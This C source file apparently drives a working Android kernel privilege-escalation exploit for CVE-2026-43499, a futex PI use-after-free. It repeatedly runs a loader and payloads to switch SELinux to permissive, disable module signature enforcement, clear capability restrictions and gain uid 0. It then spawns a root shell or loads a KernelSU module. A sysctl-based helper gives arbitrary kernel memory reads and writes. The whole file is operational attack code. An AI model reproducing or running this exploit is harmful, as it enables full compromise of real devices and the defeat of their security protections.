/*
 * dco-exploit - self-contained CVE-2026-43499 privilege escalation.
 * Every mode is built on the 43499 (futex PI dangling-waiter UAF) write
 * primitive and starts from a plain adb shell.
 *
 * Modes:
 *   --permissive-selinux     write selinux_state.enforcing = 0 via 43499
 *   --disable-sig-enforcing  write kernel sig_enforce = 0 via 43499
 *   --full-bakasu            ONE 43499 donor-root run: permissive + caps +
 *                            bset + securebits cleared + uid=0 + sig_enforce=0,
 *                            then libksud insmod of the embedded
 *                            BakaSU/KernelSU ko in the same root process
 *   --root-shell             same single-run chain (7 walks) -> interactive
 *                            root sh with CAP_SYS_MODULE; sig_enforce is left
 *                            untouched unless --disable-sig-enforcing is also
 *                            given (+1 walk).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#include "embed.h"

/* Extract/operate next to the binary that was actually staged. The app stages
 * to /data/local/tmp/ghostlock-dco; a hardcoded /data/local/tmp/dco-exploit can
 * be owned by a stale u0_a231 dir and is unreachable from the shell domain.
 * WORKDIR="." plus a chdir() to /proc/self/exe's dirname in main() keeps every
 * "cd %s" / WORKDIR "/file" below working unchanged and path-independent. */
#define WORKDIR "."

static int g_permissive = 0, g_sigoff = 0, g_bakasu = 0;
static int g_rootshell = 0;
/* Absolute dir holding this ELF (resolved once in main after chdir). Passed to
 * bakasu_insmod.sh so it cd's to the staged artifacts regardless of workdir. */
static char g_workdir_abs[4096] = "/data/local/tmp/dco-exploit";
/* Full /proc/self/exe path; exported as DCO_SELF for the root scripts. */
static char g_self_exe[4096] = "/data/local/tmp/dco-exploit/dco-exploit";

static void usage(const char *p)
{
    fprintf(stderr,
        "usage: %s [options]\n"
        "  --permissive-selinux     SELinux -> permissive (43499 write prim)\n"
        "  --disable-sig-enforcing  module sig_enforce -> 0 (43499 write prim)\n"
        "  --full-bakasu            full chain: one donor-root run (permissive\n"
        "                           + caps + securebits + uid=0 + sigoff) ->\n"
        "                           libksud insmod embedded BakaSU/KernelSU ko\n"
        "  --root-shell             standalone: single 43499 run -> uid=0 + caps\n"
        "                           (permissive) -> interactive root sh;\n"
        "                           retries bad matches.\n"
        "                           sig_enforce stays on unless combined with\n"
        "                           --disable-sig-enforcing (+1 walk)\n"
        "  -h, --help               this help\n", p);
}

static int parse_args(int argc, char **argv)
{
    int i;
    if (argc == 1) { usage(argv[0]); return -1; }
    for (i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--permissive-selinux")) g_permissive = 1;
        else if (!strcmp(argv[i], "--disable-sig-enforcing")) g_sigoff = 1;
        else if (!strcmp(argv[i], "--full-bakasu")) g_bakasu = 1;
        else if (!strcmp(argv[i], "--root-shell")) g_rootshell = 1;
        else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
            usage(argv[0]); return -1;
        } else {
            fprintf(stderr, "unknown option: %s\n", argv[i]);
            usage(argv[0]); return -1;
        }
    }
    /* --full-bakasu does permissive + sigoff internally; firing the
     * single-step flags twice is harmful, so discard them when both present. */
    if (g_bakasu) {
        if (g_permissive || g_sigoff)
            fprintf(stderr,
                "[*] --full-bakasu implies permissive + sigoff; "
                "ignoring --permissive-selinux / --disable-sig-enforcing\n");
        g_permissive = g_sigoff = 0;
    }
    /* --root-shell is standalone: it owns this boot's 43499 payload run.
     * --disable-sig-enforcing is the one flag honored alongside it: plain
     * root shell does not need sigoff (only insmod does), so sig_enforce is
     * written to 0 only when explicitly requested. */
    if (g_rootshell) {
        if (g_permissive || g_bakasu)
            fprintf(stderr,
                "[*] --root-shell is standalone; ignoring --permissive-selinux / "
                "--full-bakasu flags\n");
        g_permissive = g_bakasu = 0;
    }
    return 0;
}

static void banner(void)
{
    fprintf(stderr,
        "\n=== dco-exploit (CVE-2026-43499 chain) ===\n"
        "    single-run 43499 -> root -> KernelSU LKM\n"
        "    mode: %s\n\n",
        g_rootshell ? "root-shell" :
        (g_bakasu ? "full-bakasu" :
        (g_permissive ? "permissive-selinux" :
        (g_sigoff ? "disable-sig-enforcing" : "none"))));
}

/* Run a shell command via /system/bin/sh -c, inherit stdio. */
static int run_sh(const char *cmd)
{
    int st;
    pid_t pid = fork();
    if (pid < 0) { perror("fork"); return -1; }
    if (pid == 0) {
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        perror("execl sh"); _exit(127);
    }
    if (waitpid(pid, &st, 0) < 0) { perror("waitpid"); return -1; }
    if (WIFEXITED(st)) return WEXITSTATUS(st);
    return 128 + (WIFSIGNALED(st) ? WTERMSIG(st) : 0);
}

/* Read /sys/fs/selinux/enforce; return 0/1, or -1 on error. */
static int get_enforce(void)
{
    FILE *f = fopen("/sys/fs/selinux/enforce", "r");
    int v = -1;
    if (!f) return -1;
    if (fscanf(f, "%d", &v) != 1) v = -1;
    fclose(f);
    return v;
}

static const char *get_bootid(void)
{
    static char b[64];
    FILE *f = fopen("/proc/sys/kernel/random/boot_id", "r");
    b[0] = 0;
    if (!f) return b;
    if (fgets(b, sizeof(b), f)) {
        size_t n = strlen(b);
        while (n && (b[n-1] == '\n' || b[n-1] == '\r')) b[--n] = 0;
    }
    fclose(f);
    return b;
}

/* Reboot detection that survives the exploit's boot_id sysctl hijack: once the
 * walk chain redirects boot_id.ctl_table[].data, /proc/sys/kernel/random/
 * boot_id prints whatever is at the stale target, so the old boot_id string
 * comparison produced false "reboot" verdicts after any chain attempt.
 * /proc/uptime monotonically increases; a decrease means a real reboot. */
static double get_uptime(void)
{
    FILE *f = fopen("/proc/uptime", "r");
    double u = -1.0;
    if (!f) return -1.0;
    if (fscanf(f, "%lf", &u) != 1) u = -1.0;
    fclose(f);
    return u;
}

/* Count occurrences of needle in a (possibly growing) log file. */
static int log_count(const char *path, const char *needle, int *readable)
{
    static char buf[1 << 20];
    FILE *f = fopen(path, "r");
    size_t n;
    int c = 0;
    if (readable) *readable = 0;
    if (!f) return 0;
    n = fread(buf, 1, sizeof(buf) - 1, f);
    fclose(f);
    buf[n] = 0;
    if (readable) *readable = 1;
    {
        const char *p = buf;
        while ((p = strstr(p, needle)) != NULL) { c++; p += strlen(needle); }
    }
    return c;
}

/*
 * Single-run 43499 donor-root chain -> uid=0 + caps -> exec a root script.
 *
 * ONE payload run (gl_preload_root.so, 9-slot lock rotation, donor-root):
 *   3 walks  locate our task (tasks.prev -> donor.parent -> parent.pid)
 *   1 walk   read cred
 *   1 walk   selinux enforcing := 0
 *   1 walk   cap_effective
 *   1 walk   cap_bset
 *   1 walk   securebits (cred+0x24, low 12 bits 0x1c0 -> NOROOT /
 *            NO_SETUID_FIXUP / KEEP_CAPS clear, so execve keeps caps)
 *   1 walk   zero-parasite sysctl bootstrap (A.data := &A.data)
 *   donor setresuid(0,0,0), then /system/bin/sh -c <script> as uid=0 with
 *   CAP_SYS_MODULE; the script inherits DCO_ROOT_MARKER and DCO_SELF.
 *   The root script runs `dco-exploit --zp restore` (restores
 *   sysctl_bootid.data) and, when DCO_WANT_SIGOFF=1, `--zp sigoff`
 *   (clears sig_enforce) through the two sysctl files: no extra walks.
 *
 * Used by:
 *   --root-shell   script=root_shell.sh     marker=.root_shell_ok   sigoff=opt
 *   --full-bakasu  script=bakasu_insmod.sh  marker=.bakasu_ok       sigoff=1
 *                  (loads the embedded KernelSU ko in the same root process)
 *
 * Success is a lottery per loader process (KernelSnitch must find a TRUE
 * 5/5 module-base match; a bad match gives a dead first walk, usually
 * reboots).  While a loader stays in its KernelSnitch retry loop it leaks
 * ~120 children per retry, so after 2 retries with no match we kill the
 * loader and start a fresh process.
 */
static int run_43499_shell_chain(const char *label, const char *script,
                                 const char *marker, int want_sigoff)
{
    char cmd[4096];
    char b0[64];
    char logf[64];
    char mark_test[600];
    int try;
    double up0 = get_uptime();

    snprintf(mark_test, sizeof(mark_test), "test -s " WORKDIR "/%s", marker);
    snprintf(b0, sizeof(b0), "%s", get_bootid());
    fprintf(stderr, "[+] %s: boot=%s uptime=%.0f\n", label, b0, up0);
    fprintf(stderr, "[+] %s: single 43499 chain -> uid=0+caps -> %s\n",
            label, script);

    for (try = 1; try <= 30; try++) {
        pid_t pid;
        int st = 0, matched = 0, early = 0, exited = 0;

        {
            double upnow = get_uptime();
            if (up0 >= 0.0 && upnow >= 0.0 && upnow + 2.0 < up0) {
                fprintf(stderr, "[-] %s: reboot detected (uptime "
                        "%.0f -> %.0f); rerun after the device is back\n",
                        label, up0, upnow);
                return 1;
            }
            if (upnow >= 0.0) up0 = upnow;
        }
        snprintf(logf, sizeof(logf), ".log_%s_%d", label, try);
        /* Clean proof marker, old log and stale loader processes. */
        {
            char clean[768];
            snprintf(clean, sizeof(clean),
                "cd " WORKDIR " && rm -f %s %s .zp_armed; "
                "for p in $(ps -A -o PID,NAME | awk '$2==\"loader\"{print $1}'); "
                "do kill -9 $p 2>/dev/null; done", marker, logf);
            run_sh(clean);
        }

        fprintf(stderr, "[*] %s: attempt %d (3-walk zp chain%s)\n",
                label, try, want_sigoff ? ", sigoff" : "");
        snprintf(cmd, sizeof(cmd),
            "cd %s && timeout 3600 env "
            "DCO_ROOT_MARKER='%s/%s' DCO_SELF='%s' DCO_WANT_SIGOFF=%d "
            "LIO_KR_ESCALATE=1 LIO_REL_ZP3=1 LIO_KR_ABORT_DEAD=1 "
            "LIO_KR_NO_VERIFY=1 LIO_KR_NO_HOLDER=1 LIO_KR_NO_PARENT_EXEC=1 "
            "LIO_KR_SHELL=%s/%s LIO_KR_READ_CHAN=bootid "
            "LIO_KR_FORK_READ=1 LIO_KR_FORK_FRESH=1 LIO_KR_FORK_WRITE=1 "
            "LIO_KR_FORK_ATTEMPTS=1 LIO_USE_PAYLOAD_LOCK=1 "
            "LIO_KR_PSELECT_MS=8000 LIO_KS_COLLISIONS=6 LIO_KR_LOCK_ROT=1 "
            "LIO_KR_FRESH_DONOR=1 LIO_KR_DONOR_ROOT=1 "
            "LIO_KR_CHURN_MS=150 LIO_KR_CHURN_MAX=96 "
            "LIO_KR_DELAY_US=20000 "
            "LIO_PRE_YIELDS=0 LIO_POST_YIELDS=0 "
            "LIO_RECLAIM_SENDS=32 LIO_PCP_SENDS=8 "
            "./loader ./gl_preload_root.so 2>&1 | tee %s",
            WORKDIR, g_workdir_abs, marker, g_self_exe, want_sigoff ? 1 : 0,
            g_workdir_abs, script, logf);

        pid = fork();
        if (pid < 0) { perror("fork"); return 1; }
        if (pid == 0) {
            execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
            _exit(127);
        }

        for (;;) {
            int rd = 0, r;
            usleep(500000);
            if (!matched) {
                int retries = log_count(logf, "prepare_kernel_page retry", &rd);
                if (rd && log_count(logf, "match 5/5", &rd) > 0) {
                    matched = 1;
                    fprintf(stderr, "[+] %s: match 5/5 seen; chain "
                            "running (%s follows)\n", label, script);
                } else if (retries >= 2) {
                    fprintf(stderr, "[*] %s: attempt %d no match after "
                            "2 retries -> kill & retry fresh process\n",
                            label, try);
                    run_sh("for p in $(ps -A -o PID,NAME | awk '$2==\"loader\"{print $1}'); "
                           "do kill -9 $p 2>/dev/null; done");
                    early = 1;
                    break;
                }
            }
            r = waitpid(pid, &st, WNOHANG);
            if (r == pid) { exited = 1; break; }
            if (r < 0) { exited = 1; break; }
        }
        if (early) {
            kill(pid, SIGKILL);
            waitpid(pid, &st, 0);
        } else if (!exited) {
            waitpid(pid, &st, 0);
        }

        {
            double upnow = get_uptime();
            if (up0 >= 0.0 && upnow >= 0.0 && upnow + 2.0 < up0) {
                fprintf(stderr, "[-] %s: reboot during attempt %d "
                        "(uptime %.0f -> %.0f); rerun after the device is "
                        "back\n", label, try, up0, upnow);
                return 1;
            }
            if (upnow >= 0.0) up0 = upnow;
        }
        if (run_sh(mark_test) == 0) {
            fprintf(stderr, "[+] %s: DONE (proof %s/%s)\n",
                    label, g_workdir_abs, marker);
            return 0;
        }
        fprintf(stderr, "[-] %s: attempt %d ended%s without success; retrying\n",
                label, try, matched ? " after match" : "");
    }
    fprintf(stderr, "[-] %s: all attempts exhausted; try again\n", label);
    return 1;
}

/*
 * Stage 1: drive the 43499 write primitive through its preload payload using
 * the in-tree loader. Target is selected by env: LIO_SELINUX_OFF (permissive)
 * or LIO_SIGOFF (module signature enforcement). The remaining LIO_* settings
 * are the tuned fork/pselect configuration for the futex PI-walker. On success
 * stop immediately - re-firing the primitive risks a kernel panic.
 */
static int run_43499(int want_sigoff)
{
    char cmd[2048];
    const char *boot0 = get_bootid();
    char b0[64];
    int try, rc = -1;
    snprintf(b0, sizeof(b0), "%s", boot0);

    const char *goal_env = want_sigoff
        ? "LIO_SIGOFF=1"
        : "LIO_SELINUX_OFF=1";
    const char *so = want_sigoff
        ? "gl_preload_sigoff.so"
        : "gl_preload.so";

    fprintf(stderr, "[+] 43499: target=%s boot=%s payload=%s\n",
            want_sigoff ? "sig_enforce" : "SELinux permissive", b0, so);

    for (try = 1; try <= 6; try++) {
        const char *boot_now = get_bootid();
        if (strcmp(boot_now, b0)) {
            fprintf(stderr, "[!] reboot detected (%s -> %s), stop\n", b0, boot_now);
            snprintf(b0, sizeof(b0), "%s", boot_now);
        }
        snprintf(cmd, sizeof(cmd),
            "cd %s && timeout 400 env LIO_KR_ESCALATE=1 "
            "LIO_USE_PAYLOAD_LOCK=1 LIO_KR_FORK_WRITE=1 "
            "LIO_KR_FORK_ATTEMPTS=1 LIO_KR_PSELECT_MS=8000 "
            "LIO_KS_COLLISIONS=6 %s "
            "./loader ./%s 2>&1 | tee .log_43499_%d",
            WORKDIR, goal_env, so, try);
        rc = run_sh(cmd);

        /* Success: enforce reads 0 for SELinux, N for sig. */
        if (!want_sigoff) {
            if (get_enforce() == 0) {
                fprintf(stderr, "[+] 43499: SELinux permissive LANDED\n");
                return 0;
            }
        } else {
            FILE *f = fopen("/sys/module/module/parameters/sig_enforce", "r");
            char c = 0;
            if (f) { c = (char)fgetc(f); fclose(f); }
            if (c == 'N') {
                fprintf(stderr, "[+] 43499: sig_enforce=N LANDED\n");
                return 0;
            }
        }
        fprintf(stderr, "[-] 43499 try %d failed (rc=%d), retrying\n", try, rc);
    }
    return -1;
}

/*
 * --zp: parasite-free kernel r/w helper used by the root scripts after the
 * chain's bootstrap walk (A.data := &A.data).  Uses the two sysctl files:
 *   pwrite(A, "&B.data")  -> B.data := &B.data   (first call: A.data := &B.data)
 *   pwrite(A, "TARGET")   -> B.data := TARGET
 *   pwrite(B, "VALUE")    -> *(u64*)TARGET = VALUE
 *   read(B)               -> *(u64*)TARGET   (via pwrite(A,"TARGET"))
 * Addresses come from the payload's env (DCO_ZP_*).  Run as uid 0.
 */
static const char *ZP_A_PATH = "/proc/sys/vm/user_reserve_kbytes";
static const char *ZP_B_PATH = "/proc/sys/vm/admin_reserve_kbytes";

static unsigned long long zp_env(const char *n)
{
    const char *e = getenv(n);
    if (!e || !*e) {
        fprintf(stderr, "[zp] missing env %s\n", n);
        return 0;
    }
    return strtoull(e, NULL, 0);
}

static int zp_pw(int fd, const char *s)
{
    ssize_t w = pwrite(fd, s, strlen(s), 0);
    if (w != (ssize_t)strlen(s)) {
        fprintf(stderr, "[zp] pwrite(%d, \"%s\") = %zd errno=%d\n",
                fd, s, w, errno);
        return -1;
    }
    return 0;
}

static int zp_knob(int fa, int fb, unsigned long long tgt)
{
    char buf[32];
    (void)fb;
    snprintf(buf, sizeof(buf), "0x%llx", zp_env("DCO_ZP_BDATA"));
    if (zp_pw(fa, buf)) return -1;
    snprintf(buf, sizeof(buf), "0x%llx", tgt);
    if (zp_pw(fa, buf)) return -1;
    return 0;
}

static int zp_write64(int fa, int fb, unsigned long long tgt,
                      unsigned long long val)
{
    char buf[32];
    if (zp_knob(fa, fb, tgt)) return -1;
    snprintf(buf, sizeof(buf), "0x%llx", val);
    return zp_pw(fb, buf);
}

static int zp_read64(int fa, int fb, unsigned long long tgt,
                     unsigned long long *out)
{
    char buf[128];
    memset(buf, 0, sizeof(buf));
    if (zp_knob(fa, fb, tgt)) return -1;
    ssize_t r = pread(fb, buf, sizeof(buf) - 1, 0);
    if (r <= 0) {
        fprintf(stderr, "[zp] pread(B) = %zd errno=%d\n", r, errno);
        return -1;
    }
    errno = 0;
    char *end = NULL;
    unsigned long long v = strtoull(buf, &end, 10);
    if (end == buf || errno) {
        fprintf(stderr, "[zp] parse \"%s\" failed\n", buf);
        return -1;
    }
    *out = v;
    return 0;
}

static int zp_main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s --zp <restore|sigoff|write A V|read A>\n",
                argv[0]);
        return 2;
    }
    const char *op = argv[2];
    int fa = open(ZP_A_PATH, O_WRONLY | O_CLOEXEC);
    int fb = open(ZP_B_PATH, O_RDWR | O_CLOEXEC);
    if (fa < 0 || fb < 0) {
        fprintf(stderr, "[zp] open sysctl failed: A=%d B=%d errno=%d\n",
                fa, fb, errno);
        return 1;
    }
    int rc = 0;
    unsigned long long a_data = zp_env("DCO_ZP_ADATA");
    if (!a_data) {
        fprintf(stderr, "[zp] missing DCO_ZP_ADATA (not armed); nothing to do\n");
        rc = 0;
        goto out;
    }
    if (!strcmp(op, "restore")) {
        unsigned long long ctl = zp_env("DCO_ZP_BOOTID_CTL");
        unsigned long long orig = zp_env("DCO_ZP_BOOTID_ORIG");
        unsigned long long mode_va = zp_env("DCO_ZP_AMODE");
        if (zp_write64(fa, fb, ctl, orig)) { rc = 1; goto out; }
        unsigned long long rb = 0;
        if (zp_read64(fa, fb, ctl, &rb) == 0)
            fprintf(stderr, "[zp] bootid ctl.data=%016llx (want %016llx)\n", rb, orig);
        if (mode_va && zp_write64(fa, fb, mode_va, 0x000001a400000008ULL))
            { rc = 1; goto out; }
        fprintf(stderr, "[zp] sysctl_bootid.data restored; A.maxlen/mode repaired\n");
    } else if (!strcmp(op, "sigoff")) {
        unsigned long long sig = zp_env("DCO_ZP_SIGENFORCE");
        if (zp_write64(fa, fb, sig, 0)) { rc = 1; goto out; }
        unsigned long long rb = 0;
        if (zp_read64(fa, fb, sig, &rb) == 0)
            fprintf(stderr, "[zp] sig_enforce@%016llx = %016llx (want 0)\n", sig, rb);
    } else if (!strcmp(op, "write") && argc >= 5) {
        if (zp_write64(fa, fb, strtoull(argv[3], NULL, 0),
                       strtoull(argv[4], NULL, 0))) rc = 1;
    } else if (!strcmp(op, "read") && argc >= 4) {
        unsigned long long v = 0;
        if (zp_read64(fa, fb, strtoull(argv[3], NULL, 0), &v)) rc = 1;
        else printf("0x%llx\n", v);
    } else {
        fprintf(stderr, "unknown --zp op: %s\n", op);
        rc = 2;
    }
out:
    close(fa);
    close(fb);
    return rc;
}

int main(int argc, char **argv)
{
    char exe[4096];
    ssize_t n;
    char *slash;

    /* cd to the directory holding this ELF so WORKDIR (".") resolves to the
     * staged copy's own folder, never a stale/hijacked path. */
    n = readlink("/proc/self/exe", exe, sizeof(exe) - 1);
    if (n > 0) {
        exe[n] = 0;
        snprintf(g_self_exe, sizeof(g_self_exe), "%s", exe);
        slash = strrchr(exe, '/');
        if (slash && slash != exe) {
            *slash = 0;
            if (chdir(exe) != 0)
                fprintf(stderr, "[!] chdir(%s) failed: %s\n", exe, strerror(errno));
        }
    }
    if (getcwd(g_workdir_abs, sizeof(g_workdir_abs)) == NULL)
        snprintf(g_workdir_abs, sizeof(g_workdir_abs), "%s", ".");
    if (argc >= 2 && !strcmp(argv[1], "--zp")) {
        return zp_main(argc, argv);
    }
    fprintf(stderr, "[*] workdir=%s\n", g_workdir_abs);

    if (parse_args(argc, argv) < 0) return 2;
    banner();

    /* Self-extract every embedded artifact before any stage runs. */
    embed_info();
    if (embed_extract(WORKDIR) != 0) {
        fprintf(stderr, "[-] failed to extract embedded assets\n");
        return 2;
    }

    if (g_rootshell) {
        return run_43499_shell_chain("root-shell", "root_shell.sh",
                                     ".root_shell_ok", g_sigoff);
    }

    if (g_permissive || g_sigoff) {
        return run_43499(g_sigoff);
    }

    if (g_bakasu) {
        /* Pure 43499 full chain: one donor-root run with sigoff, then
         * bakasu_insmod.sh (running as uid=0 with CAP_SYS_MODULE) lowers
         * kptr_restrict and libksud-insmods the embedded KernelSU ko. */
        return run_43499_shell_chain("full-bakasu", "bakasu_insmod.sh",
                                     ".bakasu_ok", 1);
    }

    usage(argv[0]);
    return 2;
}
